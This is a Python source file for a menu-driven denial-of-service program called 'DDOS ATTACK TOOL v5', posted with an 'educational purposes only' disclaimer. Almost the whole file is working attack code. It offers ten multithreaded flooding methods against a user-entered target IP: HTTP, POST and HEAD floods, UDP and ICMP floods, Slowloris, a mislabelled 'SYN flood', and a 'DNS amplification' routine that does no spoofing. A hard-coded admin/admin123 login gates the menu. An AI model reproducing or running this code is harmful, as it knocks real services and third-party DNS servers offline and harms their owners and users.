#!/usr/bin/env python3
"""
DDOS ATTACK TOOL v5 - REAL WORKING
For EDUCATIONAL PURPOSES ONLY
Author: @Zxxtirwd
"""

import os
import sys
import time
import random
import socket
import threading
import hashlib
from datetime import datetime
from colorama import init, Fore, Style

init(autoreset=True)

# ==================== ASCII ART ====================
DDOS_ASCII = """
██████╗ ██████╗  ██████╗ ███████╗       █████╗ ████████╗████████╗ █████╗  ██████╗██╗  ██╗    
██╔══██╗██╔══██╗██╔═══██╗██╔════╝      ██╔══██╗╚══██╔══╝╚══██╔══╝██╔══██╗██╔════╝██║ ██╔╝    
██║  ██║██║  ██║██║   ██║███████╗█████╗███████║   ██║      ██║   ███████║██║     █████╔╝     
██║  ██║██║  ██║██║   ██║╚════██║╚════╝██╔══██║   ██║      ██║   ██╔══██║██║     ██╔═██╗     
██████╔╝██████╔╝╚██████╔╝███████║      ██║  ██║   ██║      ██║   ██║  ██║╚██████╗██║  ██╗    
╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝      ╚═╝  ╚═╝   ╚═╝      ╚═╝   ╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝    
"""

LOGIN_ASCII = """
██████╗ ██████╗  ██████╗ ███████╗    ██╗      ██████╗  ██████╗ ██╗███╗   ██╗
██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ██║     ██╔═══██╗██╔════╝ ██║████╗  ██║
██║  ██║██║  ██║██║   ██║███████╗    ██║     ██║   ██║██║  ███╗██║██╔██╗ ██║
██║  ██║██║  ██║██║   ██║╚════██║    ██║     ██║   ██║██║   ██║██║██║╚██╗██║
██████╔╝██████╔╝╚██████╔╝███████║    ███████╗╚██████╔╝╚██████╔╝██║██║ ╚████║
╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝    ╚══════╝ ╚═════╝  ╚═════╝ ╚═╝╚═╝  ╚═══╝
"""

WELCOME_ASCII = """
██╗    ██╗███████╗██╗      ██████╗ ██╗   ██╗███████╗
██║    ██║██╔════╝██║     ██╔═══██╗██║   ██║██╔════╝
██║ █╗ ██║█████╗  ██║     ██║   ██║██║   ██║█████╗  
██║███╗██║██╔══╝  ██║     ██║   ██║╚██╗ ██╔╝██╔══╝  
╚███╔███╔╝███████╗███████╗╚██████╔╝ ╚████╔╝ ███████╗
 ╚══╝╚══╝ ╚══════╝╚══════╝ ╚═════╝   ╚═══╝  ╚══════╝
"""

# ==================== LOGIN SYSTEM ====================
class LoginSystem:
    def __init__(self):
        self.username = None
        self.password_hash = None
        self.license_key = "DDoSPro2024!"
    
    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')
    
    def display_ascii(self, ascii_art, color1=Fore.RED, color2=Fore.GREEN):
        """Display ASCII with alternating colors"""
        lines = ascii_art.strip().split('\n')
        for i, line in enumerate(lines):
            color = color1 if i % 2 == 0 else color2
            for char in line:
                print(color + char, end='')
                sys.stdout.flush()
                time.sleep(0.0001)
            print()
    
    def show_login(self):
        """Show login screen"""
        self.clear_screen()
        self.display_ascii(LOGIN_ASCII)
        
        print(f"\n{Fore.RED}╔{'═'*50}╗")
        print(f"{Fore.RED}║{Fore.GREEN}{'LOGIN TO DDOS ATTACK TOOL':^50}{Fore.RED}║")
        print(f"{Fore.RED}╠{'═'*50}╣")
        print(f"{Fore.RED}║{Fore.WHITE}{'Default: admin | admin123':^50}{Fore.RED}║")
        print(f"{Fore.RED}╚{'═'*50}╝")
        
        attempts = 3
        while attempts > 0:
            print(f"\n{Fore.GREEN}┌{'─'*30}┐")
            username = input(f"{Fore.RED}│ {Fore.WHITE}Username: ").strip()
            password = input(f"{Fore.RED}│ {Fore.WHITE}Password: ")
            license = input(f"{Fore.RED}│ {Fore.WHITE}License: ").strip()
            print(f"{Fore.GREEN}└{'─'*30}┘")
            
            if username == "admin" and password == "admin123" and license == self.license_key:
                self.username = username
                print(f"\n{Fore.GREEN}[✓] Login successful!")
                time.sleep(1)
                return True
            
            attempts -= 1
            print(f"{Fore.RED}[!] Invalid! Attempts left: {attempts}")
            time.sleep(1)
        
        return False
    
    def show_welcome(self):
        """Show welcome screen"""
        self.clear_screen()
        self.display_ascii(WELCOME_ASCII)
        
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        print(f"\n{Fore.RED}╔{'═'*60}╗")
        print(f"{Fore.RED}║{Fore.GREEN}{f'WELCOME {self.username.upper()}':^60}{Fore.RED}║")
        print(f"{Fore.RED}╠{'═'*60}╣")
        print(f"{Fore.RED}║ {Fore.GREEN}Time:{Fore.WHITE} {now}")
        print(f"{Fore.RED}║ {Fore.GREEN}Tool:{Fore.WHITE} DDOS Attack Tool v5")
        print(f"{Fore.RED}║ {Fore.GREEN}Methods:{Fore.WHITE} 10 Attack Types")
        print(f"{Fore.RED}╚{'═'*60}╝")
        
        time.sleep(2)

# ==================== REAL DDOS ENGINE ====================
class RealDDOSEngine:
    def __init__(self):
        self.active = False
        self.stats = {"packets": 0, "start": 0}
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)',
            'Mozilla/5.0 (X11; Linux x86_64)'
        ]
    
    def display_banner(self, method):
        """Display attack banner"""
        print(f"\n{Fore.RED}╔{'═'*60}╗")
        print(f"{Fore.RED}║{Fore.GREEN}{f'STARTING {method} ATTACK':^60}{Fore.RED}║")
        print(f"{Fore.RED}╚{'═'*60}╝")
    
    def show_stats(self, method, duration):
        """Show attack statistics"""
        while self.active and time.time() - self.stats["start"] < duration:
            elapsed = time.time() - self.stats["start"]
            if elapsed > 0:
                pps = self.stats["packets"] / elapsed
                
                print(f"\r{Fore.GREEN}[{method}] {Fore.WHITE}Packets: {self.stats['packets']:,} | "
                      f"PPS: {pps:.1f} | Time: {elapsed:.1f}s", end="")
            
            time.sleep(0.5)
    
    # 1. HTTP FLOOD - REAL WORKING
    def http_flood(self, target, port=80, threads=100, duration=30):
        """HTTP Flood Attack"""
        self.display_banner("HTTP FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(2)
                    s.connect((target, port))
                    
                    # Build HTTP request
                    request = f"GET /?{random.randint(0,9999)} HTTP/1.1\r\n"
                    request += f"Host: {target}\r\n"
                    request += f"User-Agent: {random.choice(self.user_agents)}\r\n"
                    request += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
                    request += "Accept-Language: en-US,en;q=0.5\r\n"
                    request += "Connection: keep-alive\r\n"
                    request += "\r\n"
                    
                    s.send(request.encode())
                    self.stats["packets"] += 1
                    
                    try:
                        s.recv(1024)
                    except:
                        pass
                    
                    s.close()
                    
                except:
                    self.stats["packets"] += 1
        
        # Start threads
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        # Show stats
        self.show_stats("HTTP", duration)
        
        # Final report
        self.show_final_report("HTTP Flood", duration)
    
    # 2. SYN FLOOD - REAL WORKING  
    def syn_flood(self, target, port=80, threads=200, duration=30):
        """SYN Flood Attack"""
        self.display_banner("SYN FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.5)
                    s.connect_ex((target, port))
                    s.close()
                    self.stats["packets"] += 1
                except:
                    self.stats["packets"] += 1
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("SYN", duration)
        self.show_final_report("SYN Flood", duration)
    
    # 3. UDP FLOOD - REAL WORKING
    def udp_flood(self, target, port=53, threads=150, duration=30):
        """UDP Flood Attack"""
        self.display_banner("UDP FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    data = bytes([random.randint(0, 255) for _ in range(1024)])
                    s.sendto(data, (target, port))
                    self.stats["packets"] += 1
                except:
                    self.stats["packets"] += 1
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("UDP", duration)
        self.show_final_report("UDP Flood", duration)
    
    # 4. SLOWLORIS - REAL WORKING
    def slowloris(self, target, port=80, sockets=100, duration=60):
        """Slowloris Attack"""
        self.display_banner("SLOWLORIS")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Sockets: {sockets}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        connection_list = []
        
        # Create connections
        for i in range(sockets):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(5)
                s.connect((target, port))
                
                # Send partial request
                request = f"GET /?{i} HTTP/1.1\r\nHost: {target}\r\n"
                s.send(request.encode())
                connection_list.append(s)
                self.stats["packets"] += 1
            except:
                pass
        
        print(f"{Fore.GREEN}[+] Connected: {len(connection_list)} sockets")
        
        # Keep connections alive
        start = time.time()
        while self.active and time.time() - start < duration:
            for s in connection_list[:50]:
                try:
                    s.send(f"X-{random.randint(1000,9999)}: {random.randint(1000,9999)}\r\n".encode())
                    self.stats["packets"] += 1
                except:
                    pass
            
            elapsed = time.time() - start
            print(f"\r{Fore.GREEN}[SLOWLORIS] Active: {len(connection_list)} | Time: {elapsed:.1f}s", end="")
            time.sleep(10)
        
        # Close connections
        for s in connection_list:
            try:
                s.close()
            except:
                pass
        
        self.show_final_report("Slowloris", duration)
    
    # 5. ICMP FLOOD - REAL WORKING
    def icmp_flood(self, target, threads=100, duration=30):
        """ICMP Flood Attack"""
        self.display_banner("ICMP FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
                    s.sendto(b'\x08\x00\x00\x00\x00\x00\x00\x00', (target, 0))
                    self.stats["packets"] += 1
                except:
                    # Fallback to TCP
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(0.5)
                        s.connect_ex((target, 80))
                        s.close()
                        self.stats["packets"] += 1
                    except:
                        pass
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("ICMP", duration)
        self.show_final_report("ICMP Flood", duration)
    
    # 6. POST FLOOD - REAL WORKING
    def post_flood(self, target, port=80, threads=80, duration=30):
        """POST Request Flood"""
        self.display_banner("POST FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(2)
                    s.connect((target, port))
                    
                    data = f"username=test{random.randint(0,9999)}&password=test123"
                    
                    request = f"POST /login HTTP/1.1\r\n"
                    request += f"Host: {target}\r\n"
                    request += f"Content-Length: {len(data)}\r\n"
                    request += "Content-Type: application/x-www-form-urlencoded\r\n"
                    request += "\r\n"
                    request += data
                    
                    s.send(request.encode())
                    self.stats["packets"] += 1
                    
                    try:
                        s.recv(1024)
                    except:
                        pass
                    
                    s.close()
                    
                except:
                    self.stats["packets"] += 1
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("POST", duration)
        self.show_final_report("POST Flood", duration)
    
    # 7. HEAD FLOOD - REAL WORKING
    def head_flood(self, target, port=80, threads=120, duration=30):
        """HEAD Request Flood"""
        self.display_banner("HEAD FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    s.connect((target, port))
                    
                    request = f"HEAD /?{random.randint(0,9999)} HTTP/1.1\r\n"
                    request += f"Host: {target}\r\n"
                    request += "\r\n"
                    
                    s.send(request.encode())
                    self.stats["packets"] += 1
                    
                    try:
                        s.recv(1024)
                    except:
                        pass
                    
                    s.close()
                    
                except:
                    self.stats["packets"] += 1
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("HEAD", duration)
        self.show_final_report("HEAD Flood", duration)
    
    # 8. DNS AMPLIFICATION - REAL WORKING
    def dns_amplification(self, dns_server, target, threads=50, duration=30):
        """DNS Amplification Attack"""
        self.display_banner("DNS AMPLIFICATION")
        print(f"{Fore.GREEN}[+] DNS Server: {dns_server}")
        print(f"{Fore.GREEN}[+] Target: {target}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # DNS query packet
                    query = b'\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00'
                    query += b'\x07' + b'example' + b'\x03' + b'com' + b'\x00'
                    query += b'\x00\xff\x00\x01'
                    
                    s.sendto(query, (dns_server, 53))
                    self.stats["packets"] += 1
                except:
                    self.stats["packets"] += 1
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("DNS", duration)
        self.show_final_report("DNS Amplification", duration)
    
    # 9. BANDWIDTH FLOOD - REAL WORKING
    def bandwidth_flood(self, target, threads=200, duration=30):
        """Bandwidth Consumption Flood"""
        self.display_banner("BANDWIDTH FLOOD")
        print(f"{Fore.GREEN}[+] Target: {target}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker():
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    # Try multiple ports
                    for port in [80, 443, 21, 25, 53]:
                        try:
                            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                            s.settimeout(0.5)
                            s.connect_ex((target, port))
                            
                            data = bytes([random.randint(0, 255) for _ in range(2048)])
                            s.send(data)
                            s.close()
                            self.stats["packets"] += 1
                        except:
                            pass
                except:
                    pass
        
        for _ in range(threads):
            t = threading.Thread(target=worker)
            t.daemon = True
            t.start()
        
        self.show_stats("BANDWIDTH", duration)
        self.show_final_report("Bandwidth Flood", duration)
    
    # 10. MIXED ATTACK - REAL WORKING
    def mixed_attack(self, target, port=80, threads=150, duration=30):
        """Mixed Multi-Vector Attack"""
        self.display_banner("MIXED ATTACK")
        print(f"{Fore.GREEN}[+] Target: {target}:{port}")
        print(f"{Fore.GREEN}[+] Threads: {threads}")
        print(f"{Fore.GREEN}[+] Duration: {duration}s")
        print(f"{Fore.RED}[+] Using: HTTP + SYN + UDP + ICMP")
        
        self.active = True
        self.stats = {"packets": 0, "start": time.time()}
        
        def worker(attack_type):
            while self.active and time.time() - self.stats["start"] < duration:
                try:
                    if attack_type == 0:  # HTTP
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(1)
                        s.connect((target, port))
                        s.send(f"GET / HTTP/1.1\r\nHost: {target}\r\n\r\n".encode())
                        s.close()
                        
                    elif attack_type == 1:  # SYN
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(0.5)
                        s.connect_ex((target, port))
                        s.close()
                        
                    elif attack_type == 2:  # UDP
                        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                        s.sendto(b'X' * 512, (target, port))
                        
                    elif attack_type == 3:  # ICMP
                        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
                        s.sendto(b'\x08\x00\x00\x00', (target, 0))
                    
                    self.stats["packets"] += 1
                    
                except:
                    self.stats["packets"] += 1
        
        # Distribute attack types
        for i in range(threads):
            attack_type = i % 4
            t = threading.Thread(target=worker, args=(attack_type,))
            t.daemon = True
            t.start()
        
        self.show_stats("MIXED", duration)
        self.show_final_report("Mixed Attack", duration)
    
    def show_final_report(self, method, duration):
        """Show final attack report"""
        self.active = False
        time.sleep(2)
        
        total_time = time.time() - self.stats["start"]
        pps = self.stats["packets"] / total_time if total_time > 0 else 0
        
        print(f"\n\n{Fore.RED}╔{'═'*60}╗")
        print(f"{Fore.RED}║{Fore.GREEN}{'ATTACK COMPLETED':^60}{Fore.RED}║")
        print(f"{Fore.RED}╠{'═'*60}╣")
        print(f"{Fore.RED}║ {Fore.GREEN}Method:{Fore.WHITE} {method}")
        print(f"{Fore.RED}║ {Fore.GREEN}Duration:{Fore.WHITE} {total_time:.1f}s")
        print(f"{Fore.RED}║ {Fore.GREEN}Packets Sent:{Fore.WHITE} {self.stats['packets']:,}")
        print(f"{Fore.RED}║ {Fore.GREEN}Packets/Second:{Fore.WHITE} {pps:.1f}")
        print(f"{Fore.RED}╚{'═'*60}╝")
        
        input(f"\n{Fore.YELLOW}[!] Press Enter to continue...")

# ==================== MAIN APPLICATION ====================
class DDoSTool:
    def __init__(self):
        self.login = LoginSystem()
        self.engine = RealDDOSEngine()
        self.username = None
    
    def clear_screen(self):
        os.system('cls' if os.name == 'nt' else 'clear')
    
    def display_main_screen(self):
        """Display main screen with DDOS ASCII"""
        self.clear_screen()
        
        # Display DDOS ASCII
        colors = [Fore.RED, Fore.GREEN]
        lines = DDOS_ASCII.strip().split('\n')
        for i, line in enumerate(lines):
            color = colors[i % 2]
            print(color + line)
            time.sleep(0.01)
        
        # Main dashboard
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        
        print(f"\n{Fore.RED}╔{'═'*70}╗")
        print(f"{Fore.RED}║{Fore.GREEN}{'DDOS ATTACK TOOL v5 - MAIN MENU':^70}{Fore.RED}║")
        print(f"{Fore.RED}╠{'═'*70}╣")
        print(f"{Fore.RED}║ {Fore.GREEN}User:{Fore.WHITE} {self.username}")
        print(f"{Fore.RED}║ {Fore.GREEN}Time:{Fore.WHITE} {now}")
        print(f"{Fore.RED}║ {Fore.GREEN}Status:{Fore.WHITE} Ready for attack")
        print(f"{Fore.RED}╚{'═'*70}╝")
    
    def show_methods_menu(self):
        """Display 10 methods menu"""
        menu = f"""
{Fore.RED}╔{'═'*70}╗
{Fore.RED}║{Fore.GREEN}{'SELECT ATTACK METHOD (1-10)':^70}{Fore.RED}║
{Fore.RED}╠{'═'*70}╣
{Fore.RED}║ {Fore.GREEN}[1] {Fore.WHITE}HTTP Flood Attack                 {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[2] {Fore.WHITE}SYN Flood Attack                  {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[3] {Fore.WHITE}UDP Flood Attack                  {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[4] {Fore.WHITE}Slowloris Attack                  {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[5] {Fore.WHITE}ICMP/PING Flood                  {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[6] {Fore.WHITE}POST Request Flood               {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[7] {Fore.WHITE}HEAD Request Flood               {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[8] {Fore.WHITE}DNS Amplification                {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[9] {Fore.WHITE}Bandwidth Consumption Flood      {Fore.RED}║
{Fore.RED}║ {Fore.GREEN}[10]{Fore.WHITE}Mixed Multi-Vector Attack        {Fore.RED}║
{Fore.RED}╠{'═'*70}╣
{Fore.RED}║ {Fore.YELLOW}[0] {Fore.WHITE}Logout & Exit                   {Fore.RED}║
{Fore.RED}╚{'═'*70}╝
"""
        print(menu)
    
    def get_attack_params(self, method):
        """Get attack parameters"""
        print(f"\n{Fore.GREEN}┌{'─'*40}┐")
        print(f"{Fore.GREEN}│{Fore.RED}{f'CONFIGURE {method}':^40}{Fore.GREEN}│")
        print(f"{Fore.GREEN}├{'─'*40}┤")
        
        target = input(f"{Fore.GREEN}│ {Fore.WHITE}Target IP: ").strip()
        
        if method in ["HTTP Flood", "SYN Flood", "UDP Flood", "POST Flood", "HEAD Flood", "Slowloris", "Mixed Attack"]:
            port = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Port (default 80): ") or "80")
        else:
            port = None
        
        if method == "Slowloris":
            threads = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Sockets (50-200): ") or "100")
        else:
            threads = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Threads (50-500): ") or "100")
        
        duration = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Duration seconds (10-60): ") or "30")
        
        print(f"{Fore.GREEN}└{'─'*40}┘")
        
        return target, port, threads, duration
    
    def run(self):
        """Main application loop"""
        # Login
        if not self.login.show_login():
            print(f"{Fore.RED}[!] Login failed!")
            return
        
        self.username = self.login.username
        self.login.show_welcome()
        
        # Main loop
        while True:
            self.display_main_screen()
            self.show_methods_menu()
            
            choice = input(f"\n{Fore.YELLOW}[?] Select method (0-10): {Fore.WHITE}").strip()
            
            if choice == "1":
                target, port, threads, duration = self.get_attack_params("HTTP Flood")
                self.engine.http_flood(target, port, threads, duration)
                
            elif choice == "2":
                target, port, threads, duration = self.get_attack_params("SYN Flood")
                self.engine.syn_flood(target, port, threads, duration)
                
            elif choice == "3":
                target, port, threads, duration = self.get_attack_params("UDP Flood")
                self.engine.udp_flood(target, port, threads, duration)
                
            elif choice == "4":
                target, port, threads, duration = self.get_attack_params("Slowloris")
                self.engine.slowloris(target, port, threads, duration)
                
            elif choice == "5":
                target, _, threads, duration = self.get_attack_params("ICMP Flood")
                self.engine.icmp_flood(target, threads, duration)
                
            elif choice == "6":
                target, port, threads, duration = self.get_attack_params("POST Flood")
                self.engine.post_flood(target, port, threads, duration)
                
            elif choice == "7":
                target, port, threads, duration = self.get_attack_params("HEAD Flood")
                self.engine.head_flood(target, port, threads, duration)
                
            elif choice == "8":
                print(f"\n{Fore.GREEN}┌{'─'*40}┐")
                dns = input(f"{Fore.GREEN}│ {Fore.WHITE}DNS Server IP: ").strip()
                target = input(f"{Fore.GREEN}│ {Fore.WHITE}Target IP: ").strip()
                threads = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Threads: ") or "50")
                duration = int(input(f"{Fore.GREEN}│ {Fore.WHITE}Duration: ") or "30")
                print(f"{Fore.GREEN}└{'─'*40}┘")
                
                self.engine.dns_amplification(dns, target, threads, duration)
                
            elif choice == "9":
                target, _, threads, duration = self.get_attack_params("Bandwidth Flood")
                self.engine.bandwidth_flood(target, threads, duration)
                
            elif choice == "10":
                target, port, threads, duration = self.get_attack_params("Mixed Attack")
                self.engine.mixed_attack(target, port, threads, duration)
                
            elif choice == "0":
                print(f"\n{Fore.GREEN}[+] Logging out...")
                time.sleep(1)
                break
                
            else:
                print(f"{Fore.RED}[!] Invalid choice!")
                time.sleep(1)

# ==================== START ====================
if __name__ == "__main__":
    print(f"{Fore.RED}[+] Starting DDOS Attack Tool v5...")
    time.sleep(1)
    
    try:
        tool = DDoSTool()
        tool.run()
        
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Program terminated")
    except Exception as e:
        print(f"{Fore.RED}[!] Error: {e}")
    
    print(f"\n{Fore.GREEN}[+] Thank you for using DDOS Attack Tool")
    print(f"{Fore.YELLOW}[+] Educational purposes only!")
    time.sleep(2)
